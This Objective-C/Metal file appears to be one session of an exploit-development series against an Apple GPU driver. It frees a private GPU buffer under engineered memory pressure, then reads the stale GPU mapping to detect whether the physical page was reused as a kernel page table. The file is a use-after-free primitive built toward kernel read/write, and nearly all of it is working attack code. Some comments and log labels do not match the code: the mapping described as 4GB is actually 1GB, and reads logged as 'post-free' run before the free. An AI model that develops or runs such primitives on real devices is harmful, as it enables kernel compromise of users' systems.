// PT_LAND — Session 26. Pure-userspace page-table landing detector.
//
// Basis (Session 25): issue-gmmu-tlbis-at-retype=1 and verify-* ABSENT on
// d23ap/24A437 => sptm_retype DOES issue GMMU TLBI but with NO completion
// verification. 16e proved (with KRW) that a GPU-mapped page can be retyped
// to XNU_PAGE_TABLE under memory pressure and reused as a leaf table.
//
// This probe asks the SAME question WITHOUT KRW, using our proven primitive:
//   if a freed-but-still-GMMU-mapped VA starts reading PTE-shaped data
//   (0x6001_xxxx or 0x1000_xxxx style, valid bit set), then that physical
//   page was retyped/reused as a page table while the stale GPU translation
//   still pointed at it => landing detected purely from the GPU side.
//
// Design:
//   L1  allocate Private MTLBuffer B (1 page, canary), capture GVA, verify read.
//   L2  free B under a scoped autoreleasepool (drops Metal ref).
//   L3  memory pressure: allocate 64MB Private chunks until free drops
//       (bounded, e.g. 24 chunks = 1.5GB), sampling nothing during.
//   L4  sparse churn: mmap PROT_NONE 4GB, then mprotect(RW) in 32MB blocks
//       and touch one byte per 16KB page to fault in leaf page tables.
//   L5  after each churn cycle, GPU-read the stale GVA; classify:
//         canary    -> mapping still points at old data page
//         zero      -> unmapped
//         PTE-like  -> LANDING (page reused as page table)
//         other     -> reused as data page (canary word differs, chunk-word shape)
//   Gates: control read each round; recoveryCount monitored.
//
// All memory ops are pure userspace; the GPU read is a legal Metal dispatch.

#import <Metal/Metal.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <stdarg.h>
#include <time.h>

static double nowUs(void){struct timespec t;clock_gettime(CLOCK_MONOTONIC,&t);return t.tv_sec*1e6+t.tv_nsec/1e3;}
static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t freePages(void){
    mach_port_t h=mach_host_self(); vm_statistics64_data_t v; mach_msg_type_number_t c=HOST_VM_INFO64_COUNT;
    if(host_statistics64(h,HOST_VM_INFO64,(host_info64_t)&v,&c)!=KERN_SUCCESS) return 0;
    return (uint64_t)v.free_count;
}
static int openRaw(io_connect_t* out){
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc) return -1;
    kern_return_t kr=IOServiceOpen(svc,mach_task_self(),1,out);
    IOObjectRelease(svc);
    return kr==KERN_SUCCESS?0:-1;
}
int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"pt_land.log"] UTF8String],"w");
    logline("PT_LAND begin — pure-userspace page-table landing detector\n");
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    if(!dev){logline("no device\n");return 1;}
    id<MTLCommandQueue> q=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "struct A{device const uint* p;};\n"
      "kernel void rd(device A& a[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=a.p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    if(!lib){logline("lib err %s\n",err.description.UTF8String);return 1;}
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:fn error:&err];
    if(!pso){logline("pso err\n");return 1;}
    const NSUInteger N=64; const size_t BYTES=N*4;
    const uint32_t CA=0xCAFE0000u;
    id<MTLBuffer> ctrl=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)ctrl.contents)[i]=0xAAAA0000u|i;
    id<MTLBuffer> argBuf=[dev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLArgumentEncoder> ae=[dev newArgumentEncoderWithArguments:@[d]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:ctrl offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0; for(int k=0;k<8;k++){if(*(uint64_t*)(ap+k*8)!=0x5555555555555555ULL){off=k*8;break;}}
    uint64_t ctrlGVA=*(uint64_t*)(ap+off);
    logline("ctrlGVA=%#llx off=%d freeStart=%llu pages (%.0fMB)\n",
        (unsigned long long)ctrlGVA,off,(unsigned long long)freePages(),freePages()*16384.0/1048576.0);

    // ---- L1: victim ----
    uint64_t vGVA=0;
    id<MTLBuffer> stage=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)stage.contents)[i]=CA|i;
    id<MTLBuffer> B=nil;
    @autoreleasepool{
        B=[dev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
        memset(argBuf.contents,0x55,64);
        [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:B offset:0 atIndex:0];
        for(int k=0;k<8;k++){uint64_t v=*(uint64_t*)(ap+k*8); if(v!=0x5555555555555555ULL){vGVA=v;break;}}
        id<MTLCommandBuffer> cb=[q commandBuffer];
        id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
        [be copyFromBuffer:stage sourceOffset:0 toBuffer:B destinationOffset:0 size:BYTES];
        [be endEncoding];[cb commit];[cb waitUntilCompleted];
        logline("L1 victim GVA=%#llx (kept alive, free AFTER pressure)\n",(unsigned long long)vGVA);
    } // B still referenced by local B — NOT freed yet
    // ---- read helper ----
    #define READ_VICTIM(tag) do{ \
        *(uint64_t*)(ap+off)=vGVA; memset(dst.contents,0,BYTES); \
        id<MTLCommandBuffer> cb2=[q commandBuffer]; \
        id<MTLComputeCommandEncoder> en=[cb2 computeCommandEncoder]; \
        [en setComputePipelineState:pso]; [en setBuffer:argBuf offset:0 atIndex:0]; \
        [en setBuffer:dst offset:0 atIndex:1]; \
        [en dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
        [en endEncoding]; [cb2 commit]; [cb2 waitUntilCompleted]; \
        uint32_t* dp=(uint32_t*)dst.contents; \
        int can=0,zr=0,pte=0,chunk=0,oth=0; uint32_t w0=dp[0],w1=dp[1]; \
        for(NSUInteger i2=0;i2<N;i2++){uint32_t v2=dp[i2]; \
            if(v2==(CA|i2))can++; \
            else if(v2==0)zr++; \
            else if((v2&0x3)==3 && ((v2>>28)&0xf)>=1 && ((v2>>28)&0xf)<=8)pte++; \
            else chunk++; } \
        const char* verdict = can==(int)N?"CANARY(still data page)": \
                              zr==(int)N?"ZERO(unmapped)": \
                              pte>0?"*** PTE-LIKE (page-table landing?) ***":"REUSED-OTHER"; \
        logline("%s w0=%08x w1=%08x can=%d zero=%d pte=%d other=%d -> %s\n",tag,w0,w1,can,zr,pte,chunk,verdict); \
    }while(0)
    READ_VICTIM("L1 post-free baseline");
    READ_VICTIM("L1 post-free again");

    // ---- L3: pressure ----
    // L3v3: slow background pressure (8MB anonymous chunks) to dodge jetsam;
    // stop when free < 400MB or 3GB reached.
    NSMutableArray* hold=[NSMutableArray array];
    __block BOOL pressDone=NO;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY,0),^{
        for(int i=0;i<384 && !pressDone;i++){   // 384 x 8MB = 3GB cap
            void* m=mmap(NULL,8<<20,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANON|MAP_NORESERVE,-1,0);
            if(m==MAP_FAILED) break;
            memset(m,0x5a,8<<20);
            [hold addObject:[NSValue valueWithPointer:m]];
            if(i%16==15){
                uint64_t fr=freePages();
                if(fr < 6250){ pressDone=YES; logline("L3 pressure stop: free=%.0fMB\n",fr*16384.0/1048576.0); }
            }
        }
        pressDone=YES;
    });
    // wait for pressure to reach target (max 40s)
    for(int t=0;t<40 && !pressDone;t++) usleep(1000000);
    logline("L3 pressure phase done, held=%lu chunks, free=%.0fMB\n",
            (unsigned long)hold.count,freePages()*16384.0/1048576.0);
    READ_VICTIM("L3a pre-free at pressure floor");
    // FREE victim NOW at pressure floor: kernel free fires while reclaim pressure max;
    // GPU mapping may linger while the physical page is retyped by churn.
    B=nil;   // drops the last Metal ref; kernel IOGPUResource::free fires (pool may reject under pressure)
    usleep(20000);
    READ_VICTIM("L3b post-free at floor");
    // ---- L4: sparse churn ----
    size_t CH=1UL<<30;
    void* base=mmap(NULL,CH,PROT_NONE,MAP_PRIVATE|MAP_ANON|MAP_NORESERVE,-1,0);
    logline("L4 mmap 4GB -> %p (errno path %s)\n",base,(base==MAP_FAILED)?"FAILED":"ok");
    if(base!=MAP_FAILED){
        for(int cyc=0;cyc<6;cyc++){
            for(int blk=0;blk<8;blk++){
                uint8_t* p=(uint8_t*)base+(size_t)blk*32*1024*1024;
                if(mprotect(p,32*1024*1024,PROT_READ|PROT_WRITE)!=0) continue;
                for(size_t o=0;o<32*1024*1024;o+=16384) p[o]=(uint8_t)(blk+cyc);
                madvise(p,32*1024*1024,MADV_DONTNEED);
            }
            char tag[64]; snprintf(tag,sizeof tag,"L4 cyc%d after churn",cyc);
            READ_VICTIM(tag);
            uint64_t rc=freePages();
            logline("L4 cyc%d free=%llu (%.0fMB)\n",cyc,(unsigned long long)rc,rc*16384.0/1048576.0);
        }
    }
    [hold removeAllObjects];
    READ_VICTIM("L5 after pressure release");
    logline("PT_LAND done\n");
    fclose(lf);
    return 0;
}}
